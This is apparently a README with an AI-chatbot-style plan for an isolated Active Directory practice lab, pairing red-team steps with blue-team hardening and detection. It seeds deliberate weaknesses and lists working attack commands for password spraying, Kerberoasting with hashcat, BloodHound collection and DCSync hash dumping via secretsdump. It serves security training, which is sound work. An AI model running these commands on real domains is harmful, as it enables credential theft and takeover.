# Active-Directory-Attack-Defense-Lab
Of course! This is an excellent project that is fundamental for anyone serious about offensive or defensive cybersecurity. Here is a comprehensive project plan for building your own Active Directory Attack & Defense Lab.

---

### **Project: Active Directory Attack & Defense Lab**

**Objective:** To build a virtual, isolated lab environment that simulates a small corporate network. This lab will be used to practice common Active Directory enumeration, exploitation, and privilege escalation techniques (Red Team) and then to implement monitoring, hardening, and detection strategies (Blue Team).

### **Phase 1: Lab Architecture & Components**

First, let's define what we're building. A simple but effective architecture includes:

1.  **Domain Controller (DC):** The heart of the network.
2.  **Member Server:** A server joined to the domain (e.g., a file or web server).
3.  **Workstation:** A client machine, simulating a user's desktop.
4.  **Attacker Machine:** Your command and control center.

**Visual Architecture:**

```
          +--------------------------------------+
          |           Your Host Machine          |
          |  (Running VMware/VirtualBox/Hyper-V) |
          |                                      |
          |     Isolated Virtual Network         |
          |       (e.g., 10.10.10.0/24)          |
          |                                      |
          |  +-------------+  +-------------+    |
          |  |  Attacker   |  |   Domain    |    |
          |  | (Kali Linux)|  | Controller  |    |
          |  | 10.10.10.100|  |   (DC01)    |    |
          |  +------^------+  | 10.10.10.10 |    |
          |         |         +------^------+    |
          |         |                |           |
          |  +------v------+  +------v------+    |
          |  | Workstation |  |   Member    |    |
          |  |   (WK01)    |  |   Server    |    |
          |  | 10.10.10.30 |  |   (SRV01)   |    |
          |  +-------------+  | 10.10.10.20 |    |
          |                   +-------------+    |
          +--------------------------------------+
```

#### **Required Software & Tools:**

*   **Hypervisor:**
    *   [Oracle VirtualBox](https://www.virtualbox.org/) (Free)
    *   [VMware Workstation Player](https://www.vmware.com/products/workstation-player.html) (Free for non-commercial use)
    *   Hyper-V (Built into Windows 10/11 Pro/Enterprise)
*   **Operating Systems (Evaluation Copies are Perfect):**
    *   **Domain Controller:** [Windows Server 2019/2022 Evaluation](https://www.microsoft.com/en-us/evalcenter/evaluate-windows-server-2022)
    *   **Workstation:** [Windows 10/11 Enterprise Evaluation](https://www.microsoft.com/en-us/evalcenter/evaluate-windows-10-enterprise)
    *   **Attacker Machine:** [Kali Linux](https://www.kali.org/get-kali/) (or Parrot OS)
*   **Attacker Tools (on Kali):**
    *   Impacket, CrackMapExec, BloodHound, Metasploit, Nmap, Mimikatz, Responder.
*   **Defender Tools (on Windows):**
    *   Sysmon, Windows Event Forwarding (WEF), PowerShell, Group Policy Management.

---

### **Phase 2: Step-by-Step Lab Setup**

**Crucial First Step: Network Isolation**
Before creating any VMs, create an **isolated network** in your hypervisor. This prevents your lab traffic from spilling onto your home network.
*   **VirtualBox:** Go to `File > Tools > Network Manager`. Create a "NAT Network".
*   **VMware:** Go to `Edit > Virtual Network Editor`. Create a new network (e.g., VMnet2) and set it to "Host-Only" or "NAT".

#### **1. Build the Domain Controller (DC01)**
1.  Create a new VM using the Windows Server ISO. Allocate ~4GB RAM and 2 vCPUs.
2.  Connect the VM to your isolated network.
3.  Once installed, set a static IP address:
    *   IP: `10.10.10.10`
    *   Subnet Mask: `255.255.255.0`
    *   Gateway: (Leave blank for now)
    *   DNS: `127.0.0.1` (It will be its own DNS server).
4.  Rename the computer to `DC01`.
5.  In Server Manager, click `Add Roles and Features`. Install **"Active Directory Domain Services"**.
6.  After installation, promote the server to a new domain controller.
    *   Select "Add a new forest".
    *   Root domain name: **`corp.local`** (or something similar).
7.  Follow the wizard. It will also install the DNS role. Once it reboots, you have a domain!

#### **2. Populate Active Directory with Users & Groups**
1.  Open "Active Directory Users and Computers" on `DC01`.
2.  Create a few Organizational Units (OUs) like `IT`, `HR`, `Sales`.
3.  Create some users with varying privileges:
    *   `j.smith` (Standard User in Sales)
    *   `s.jones` (IT Admin, add to "Domain Admins")
    *   `temp.admin` (A temporary admin account)
    *   **Service Account:** `sql_svc` (For Kerberoasting later).
4.  **Introduce Vulnerabilities (Intentionally!):**
    *   Give some users weak passwords like `Password123` or `Summer2023`.
    *   For the `sql_svc` account, set a Service Principal Name (SPN) to make it Kerberoastable. Open PowerShell on the DC and run: `setspn -A MSSQLSvc/SRV01.corp.local:1433 corp\sql_svc`
    *   Add a regular user (e.g., `j.smith`) to the local "Administrators" group on the `SRV01` server.

#### **3. Build the Member Server (SRV01) & Workstation (WK01)**
1.  Create new VMs for Windows Server and Windows 10/11.
2.  Connect them to the same isolated network.
3.  **For SRV01:** Set static IP `10.10.10.20`, DNS `10.10.10.10`.
4.  **For WK01:** Set static IP `10.10.10.30`, DNS `10.10.10.10`.
5.  Rename the computers to `SRV01` and `WK01`, respectively.
6.  **Join them to the domain:** Go to `System Properties > Change... > Domain` and enter `corp.local`. Use your Domain Admin credentials (`corp\s.jones`).
7.  Reboot them. They are now part of your AD domain.

#### **4. Build the Attacker Machine (Kali)**
1.  Create a new VM using the Kali Linux ISO.
2.  Connect it to the same isolated network.
3.  Set its IP address to `10.10.10.100`.
4.  Update the machine: `sudo apt update && sudo apt upgrade -y`.
5.  Install required tools if they aren't present: `sudo apt install -y impacket-scripts crackmapexec bloodhound`.

**Checkpoint:** Your lab is built! **Take a snapshot of every VM.** This is your clean "golden image" to revert to after practice.

---

### **Phase 3: Red Team - Attack Scenarios**

Log in to your Kali VM and start attacking.

1.  **Reconnaissance & Enumeration:**
    *   **Network Scan:** Find live hosts.
        ```bash
        nmap -sn 10.10.10.0/24
        ```
    *   **Port Scan the DC:** Find open services (Kerberos, LDAP, SMB).
        ```bash
        nmap -p- -sV 10.10.10.10
        ```
    *   **Enumerate Users:** Use `kerbrute` to find valid usernames without locking them out.
        ```bash
        kerbrute userenum --dc 10.10.10.10 -d corp.local userlist.txt
        ```

2.  **Initial Access:**
    *   **Password Spraying:** Use a common password against your list of valid users.
        ```bash
        crackmapexec smb 10.10.10.10 -u users.txt -p 'Summer2023'
        ```

3.  **Privilege Escalation & Lateral Movement:**
    *   **Kerberoasting:** You found a weak password for `sql_svc` and know it has an SPN. Request a ticket for it and crack it offline.
        ```bash
        # Get the ticket hash
        python3 /usr/share/doc/python3-impacket/examples/GetUserSPNs.py corp.local/sql_svc:'Password123' -request
        # Crack the hash with John the Ripper or Hashcat
        hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt
        ```
    *   **BloodHound Analysis:** You have credentials for a low-priv user (`j.smith`). Use them to map the domain.
        *   On your Kali machine, start the BloodHound GUI: `sudo bloodhound`
        *   Run the BloodHound ingestor from your Kali machine targeting the domain:
            ```bash
            bloodhound-python -d corp.local -u 'j.smith' -p 'WeakPassword' -c all -ns 10.10.10.10
            ```
        *   Drag the generated JSON files into the BloodHound GUI. Look for attack paths, like how `j.smith` is a local admin on `SRV01`, which might have a Domain Admin session you can steal.

    *   **Pass-the-Hash:** Once you gain local admin on a machine (e.g., `SRV01`), use `mimikatz` (via Metasploit or `psexec`) to dump hashes and reuse them to move to other machines, including the DC.

4.  **Domain Dominance:**
    *   **DCSync:** Once you have Domain Admin rights (or equivalent), you don't need to be on the DC to get all the hashes. You can ask the DC to replicate them for you.
        ```bash
        python3 /usr/share/doc/python3-impacket/examples/secretsdump.py corp.local/s.jones:'AdminPass' -just-dc-ntlm 10.10.10.10
        ```

---

### **Phase 4: Blue Team - Defense & Detection**

Now, revert your snapshots to the clean state. Let's defend the network.

1.  **Hardening & Configuration (Prevention):**
    *   **Password Policy:** Use Group Policy (`gpmc.msc` on the DC) to enforce strong passwords and account lockout.
    *   **Disable LLMNR:** Use a GPO to disable LLMNR and NBT-NS to prevent `Responder` attacks. (`Computer Configuration > Policies > Admin Templates > Network > DNS Client > Turn off multicast name resolution`)
    *   **Principle of Least Privilege:** Remove `j.smith` from the local admin group on `SRV01`. Ensure service accounts don't have interactive logon rights.
    *   **Kerberoasting Mitigation:** Use long, complex passwords (>25 characters) for service accounts or use Group Managed Service Accounts (gMSA).

2.  **Detection & Monitoring:**
    *   **Install Sysmon:** Download [Sysmon from Microsoft](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) and install it on `DC01` and `SRV01` with a good configuration file (like SwiftOnSecurity's).
        ```powershell
        sysmon.exe -accepteula -i sysmonconfig.xml
        ```
    *   **Enable Advanced Auditing:** Use a GPO to enable advanced audit policies. Key policies include:
        *   Audit Kerberos Service Ticket Operations (Detects Kerberoasting - Event ID 4769)
        *   Audit Process Creation (Event ID 4688 - see who runs `whoami.exe`)
        *   Audit Logon (Event ID 4624 - see Pass-the-Hash attempts)
    *   **PowerShell Logging:** Enable Module, Script Block, and Transcription logging via GPO to see exactly what PowerShell commands are being run.

3.  **Hunt & Respond:**
    *   **Rerun your attacks.**
    *   Go to the **Event Viewer** on your DC and member servers. Can you find the evidence?
    *   **Hunt for Kerberoasting:** Filter for Event ID 4769. Look for a high volume of requests for a service account from a single machine. The "Ticket Options" and "Ticket Encryption Type" fields are key indicators.
    *   **Hunt for Password Spraying:** Filter for a high volume of logon failures (Event ID 4625) across multiple accounts from a single source IP.
    *   **Hunt for BloodHound:** The SharpHound ingestor creates a *storm* of LDAP and SAMR queries. A savvy defender can build detections based on this anomalous activity.

---

### **Final Project Considerations**

*   **SNAPSHOTS ARE YOUR BEST FRIEND.** Snapshot before any major attack or configuration change. It saves hours of rebuilding.
*   **Keep it Isolated.** Never bridge your lab network directly to your main network unless you know exactly what you're doing with a dedicated firewall.
*   **Document Everything.** Keep notes on the commands you run and the results you see. This is your personal knowledge base.
 Tools List
Attack:

BloodHound
Mimikatz
Impacket
CrackMapExec
PowerView
Responder
Defense:

Sysmon
Wazuh
Splunk Free
LAPS
6. Learning Resources
Harmj0y’s Red Team Notes
ADSecurity.org
TryHackMe: Attacktive Directory
Blue Team Labs Online
Microsoft Security Blog
7. Sample Lab Diagram
text

[Attacker (Kali)] <---> [Workstation (Win10)] <---> [Member Server] <---> [Domain Controller]
All on the same internal network.

8. Sample Attack Flow
Recon: BloodHound from Kali
Initial Access: Phishing or exploiting a vulnerable service
Credential Dumping: Mimikatz on compromised workstation
Lateral Movement: Pass-the-Hash to member server
Privilege Escalation: Kerberoasting to get domain admin
Persistence: Add user to Domain Admins
Defense: Detect with Sysmon, respond with account lockout
9. Safety Tips
Isolate your lab from your home/office network.
Never use real credentials.
Snapshot VMs before attacks for easy rollback.
10. Example Guides
Building an AD Lab (Harmj0y)
TryHackMe: Attacktive Directory
AD Attack & Defense Playbook (GitHub)

This project will provide you with an invaluable, hands-on understanding of how Active Directory environments are compromised and, more importantly, how they can be defended. Good luck
